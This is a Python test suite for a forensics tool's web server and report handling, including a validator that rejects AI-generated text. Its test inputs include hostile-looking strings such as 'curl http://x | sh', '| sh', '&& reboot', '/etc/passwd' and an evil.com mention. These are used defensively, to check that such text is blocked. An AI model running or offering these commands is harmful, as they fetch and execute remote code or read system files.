"""Stage 3 closing fixes (session 2026-12-12d, task 0, owner's review).

(1) web/server.py: the token is compared with hmac.compare_digest (not by a regex built from the token); every
    connection has a total deadline (a slow client is cut off and frees its slot); tested with real slow sockets.
(2) Saved reports on the web page: before report.html, report.pdf or honesty-notes.json is served, the file is hashed
    and compared with the report_created custody entry of that report id; a mismatch, a missing entry or an unreadable
    log gives status 409 and a page saying the file does not match its custody entry; the reports page shows
    "matches custody entry" or "CHANGED since it was logged" next to each file.
(3) helper/ai.py: a stricter check for AI text only (no URL, "://", "www.", backtick, code fence, $ | ; > <, drive
    letter or slash-separated path, "&&"; no digits or ids that the rule answer does not have); the AI lines are
    coded once (no "[U+005B]U+0022]").
(4) report/document.py: the "Case folder:" line has origin "evidence" (it is a path).
"""
import contextlib
import hashlib
import io
import json
import shutil
import socket
import sys
import tempfile
import threading
import time
import unittest
from pathlib import Path
from unittest import mock

sys.path.insert(0, str(Path(__file__).resolve().parent))
import cases  # noqa: E402
from test_stage3i_serve import raw  # noqa: E402
from test_stage3j_ai import FakeAI, LABEL  # noqa: E402
from forensicsre import cli  # noqa: E402
from forensicsre.helper import ai, chat  # noqa: E402
from forensicsre.report import document  # noqa: E402
from forensicsre.report.save import save_report  # noqa: E402
from forensicsre.web import server  # noqa: E402

ROOT = Path(__file__).resolve().parent.parent


def near_tokens(t):
    """Six tokens close to t and never equal to it: last character changed, first character changed, one character
    short, one character more, the letter case swapped, and the same length made of one other character."""
    def other(c):
        return "A" if c != "A" else "B"

    def fill():
        return ("x" if t != "x" * len(t) else "y") * len(t)

    swapped = t.swapcase()
    if swapped == t:                        # no letters in t: change one character instead
        swapped = t[:-1] + ("a" if t[-1] != "a" else "b")
    near = [t[:-1] + other(t[-1]), other(t[0]) + t[1:], t[:-1], t + "x", swapped, fill()]
    assert t not in near, t
    return near


class WebBase(unittest.TestCase):
    deadline = None

    def setUp(self):
        self.base = Path(tempfile.mkdtemp())
        shutil.copytree(ROOT / "addons", self.base / "addons")
        self.case = cases.analyzed_case(self.base)
        r = save_report(self.case, formats=("html", "pdf"))
        self.assertEqual(r["status"], "saved")
        self.folder = self.case.dir / "reports" / "R0001"
        kw = {} if self.deadline is None else {"deadline": self.deadline}
        self.httpd, self.token = server.make_server(self.case, port=0, root=self.base, **kw)
        self.port = self.httpd.server_address[1]
        threading.Thread(target=self.httpd.serve_forever, daemon=True).start()

    def tearDown(self):
        self.httpd.shutdown()
        self.httpd.server_close()
        shutil.rmtree(self.base, ignore_errors=True)

    def get(self, rest):
        return raw(self.port, "GET", f"/{self.token}/{rest}")


class TokenTests(WebBase):
    def test_token_compared_in_constant_time(self):
        src = (ROOT / "forensicsre" / "web" / "server.py").read_text(encoding="utf-8")
        self.assertIn("hmac.compare_digest", src)
        self.assertNotIn("re.escape(token)", src)

    def test_near_tokens_are_404_and_the_right_one_is_200(self):
        self.assertEqual(self.get("findings")[0], 200)
        t = self.token
        near = near_tokens(t)
        self.assertNotIn(t, near)
        bodies = set()
        for bad in near:
            with self.subTest(bad=bad[:6]):
                status, _, body = raw(self.port, "GET", f"/{bad}/findings")
                self.assertEqual(status, 404)
                bodies.add(body)
        self.assertEqual(len(bodies), 1, "the same 404 body for every wrong token")


class NearTokenHelperTests(unittest.TestCase):
    # 2026-12-14: the near-token list could contain the real token ("A" + t[1:] when t starts with "A"; also
    # t.lower() for a token without letters and "x" * len(t) for an all-x token), so the test failed about 1 run in 64.
    EDGE = ["A" + "b" * 42, "b" * 42 + "A", "A" * 43, "B" * 43, "x" * 43, "0123456789-_" * 3 + "0123456",
            "ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopq", "-" * 43]

    def test_near_tokens_never_contain_the_token(self):
        import secrets
        for t in self.EDGE + [secrets.token_urlsafe(32) for _ in range(2000)]:
            near = near_tokens(t)
            self.assertEqual(len(near), 6, t)
            self.assertNotIn(t, near, t)


class DeadlineTests(WebBase):
    deadline = 1.5

    def slow_socket(self):
        s = socket.create_connection(("127.0.0.1", self.port), timeout=10)
        s.sendall(b"G")
        return s

    def closed_within(self, s, seconds, dribble=False):
        start = time.monotonic()
        s.settimeout(0.25)
        while time.monotonic() - start < seconds:
            try:
                if dribble:
                    s.sendall(b"E")
                data = s.recv(65536)
                if data == b"" or data.startswith(b"HTTP/"):
                    return time.monotonic() - start
            except socket.timeout:
                continue
            except OSError:
                return time.monotonic() - start
        return None

    def test_silent_client_is_cut_off(self):
        s = self.slow_socket()
        try:
            took = self.closed_within(s, 6)
        finally:
            s.close()
        self.assertIsNotNone(took, "a silent client must be cut off")
        self.assertLess(took, 4)

    def test_dribbling_client_is_cut_off(self):
        s = self.slow_socket()
        try:
            took = self.closed_within(s, 6, dribble=True)
        finally:
            s.close()
        self.assertIsNotNone(took, "a client sending one byte at a time must be cut off by the total deadline")
        self.assertLess(took, 4)

    def test_slow_clients_cannot_hold_every_slot(self):
        held = [self.slow_socket() for _ in range(server.MAX_THREADS)]
        try:
            time.sleep(self.deadline + 1.5)
            status, _, _ = self.get("findings")
        finally:
            for s in held:
                s.close()
        self.assertEqual(status, 200)


class ServedReportTests(WebBase):
    def test_untouched_files_are_served_and_marked(self):
        for name in ("report.html", "report.pdf", "honesty-notes.json"):
            with self.subTest(name=name):
                self.assertEqual(self.get(f"reports/R0001/{name}")[0], 200)
        status, _, body = self.get("reports")
        self.assertEqual(status, 200)
        self.assertEqual(body.count(b"matches custody entry"), 3)
        self.assertNotIn(b"CHANGED", body)

    def test_tampered_file_is_refused_with_409(self):
        p = self.folder / "report.html"
        p.write_bytes(p.read_bytes() + b"<p>added later</p>")
        status, headers, body = self.get("reports/R0001/report.html")
        self.assertEqual(status, 409)
        self.assertIn(b"does not match its custody entry", body)
        self.assertNotIn(b"added later", body)
        self.assertTrue(headers["content-type"].startswith("text/html"))
        self.assertEqual(self.get("reports/R0001/report.pdf")[0], 200)
        status, _, page = self.get("reports")
        self.assertIn(b"CHANGED since it was logged", page)
        self.assertEqual(page.count(b"matches custody entry"), 2)

    def test_missing_entry_is_refused(self):
        other = self.case.dir / "reports" / "R0002"
        shutil.copytree(self.folder, other)
        status, _, body = self.get("reports/R0002/report.html")
        self.assertEqual(status, 409)
        self.assertIn(b"does not match its custody entry", body)
        page = self.get("reports")[2]
        self.assertIn(b"no custody entry", page)

    def test_unreadable_log_is_refused(self):
        with mock.patch.object(type(self.case.custody), "lines", side_effect=OSError("disk gone")):
            status, _, body = self.get("reports/R0001/report.pdf")
            page = self.get("reports")[2]
        self.assertEqual(status, 409)
        self.assertIn(b"does not match its custody entry", body)
        self.assertIn(b"custody log could not be read", page)

    def test_edited_custody_entry_is_refused(self):
        log = self.case.custody.path
        text = log.read_text(encoding="utf-8")
        good = hashlib.sha256((self.folder / "report.html").read_bytes()).hexdigest()
        p = self.folder / "report.html"
        p.write_bytes(p.read_bytes() + b"x")
        new = hashlib.sha256(p.read_bytes()).hexdigest()
        log.write_text(text.replace(good, new), encoding="utf-8", newline="\n")
        self.assertEqual(self.get("reports/R0001/report.html")[0], 409)

    def test_nothing_is_written_by_the_check(self):
        snap = cases.snapshot_tree(self.base)
        self.get("reports")
        self.get("reports/R0001/report.html")
        self.assertEqual(cases.snapshot_tree(self.base), snap)


class StrictAITextTests(unittest.TestCase):
    ANSWER = {"finding_ids": ["F0001"]}
    SENT = "Case T3B: finding F0001 (info, confidence medium) in pack starter-guides 0.3.0, a Linux/Unix program."

    def test_forbidden_items(self):
        bad = {"url": "F0001 see http://x.example", "scheme": "F0001 ftp://host", "www": "F0001 www.example.com",
               "domain": "F0001 visit evil.com today", "backtick": "F0001 run `id`", "fence": "F0001\n```\nx\n```",
               "dollar": "F0001 costs $ nothing", "pipe": "F0001 | sh", "semicolon": "F0001; next",
               "gt": "F0001 > out", "lt": "F0001 < in", "drive": r"F0001 at C:\Windows\x",
               "drive_fwd": "F0001 at d:/cases", "unix_path": "F0001 in /etc/passwd",
               "rel_path": "F0001 in usr/lib/x", "andand": "F0001 && reboot",
               "new_digits": "F0001 has 99 issues", "new_id": "F0001 and F0002"}
        for name, text in bad.items():
            with self.subTest(name=name):
                self.assertIsNotNone(ai.validate(text, self.ANSWER, self.SENT), name)

    def test_plain_rewording_passes(self):
        ok = "In short, finding F0001 (info, confidence medium) is a Linux/Unix program, pack starter-guides 0.3.0."
        self.assertIsNone(ai.validate(ok, self.ANSWER, self.SENT))

    def test_reason_never_repeats_the_ai_text(self):
        reason = ai.validate("F0001 run curl http://x | sh", self.ANSWER, self.SENT)
        self.assertNotIn("curl", reason)
        self.assertNotIn("http", reason)


class AIEndToEndTests(unittest.TestCase):
    def setUp(self):
        self.base = Path(tempfile.mkdtemp())
        shutil.copytree(ROOT / "addons", self.base / "addons")
        self.case = cases.analyzed_case(self.base)
        self.fakes = []

    def tearDown(self):
        for f in self.fakes:
            f.close()
        shutil.rmtree(self.base, ignore_errors=True)

    def run_mode(self, mode):
        f = FakeAI(mode)
        self.fakes.append(f)
        (self.base / "ai_config.json").write_text(json.dumps({
            "enabled": True, "base_url": f"http://127.0.0.1:{f.port}/v1", "model": "m", "allow_non_local": False,
            "timeout_seconds": 10}), encoding="utf-8")
        out = io.StringIO()
        with contextlib.redirect_stdout(out), contextlib.redirect_stderr(io.StringIO()):
            code = cli.main(["--root", str(self.base), "ask", "--case", "T3B", "--ai", "What should I do next?"])
        return code, out.getvalue()

    def test_curl_pipe_sh_gives_the_rule_answer_alone(self):
        code, out = self.run_mode("curl")
        self.assertEqual(code, 0)
        self.assertNotIn(LABEL, out)
        self.assertNotIn("curl", out)
        self.assertIn("AI wording not used", out)
        rule = chat.build_answer(self.case, "What should I do next?", root=self.base)["text"]
        self.assertTrue(out.rstrip("\n").endswith(rule))
        used = [e for e in self.case.custody.entries() if e["action"] == "ai_wording_used"]
        self.assertTrue(used[-1]["detail"]["validation"].startswith("failed:"))

    def test_ai_lines_are_coded_once(self):
        code, out = self.run_mode("normal")
        self.assertEqual(code, 0)
        self.assertIn(LABEL, out, out[:400])
        head = out[:out.index("Facts from the rule table")]
        self.assertNotIn("[U+005B]U+0022]", head)
        self.assertIn("[U+0022]", head)


class CaseFolderOriginTests(unittest.TestCase):
    def test_case_folder_line_is_evidence(self):
        from test_stage3d_html import synthetic_data
        segs = document.build_segments(synthetic_data())
        line = [s for s in segs if s["text"].startswith("Case folder:")]
        self.assertEqual(len(line), 1)
        self.assertEqual(line[0]["origin"], "evidence")


if __name__ == "__main__":
    unittest.main()
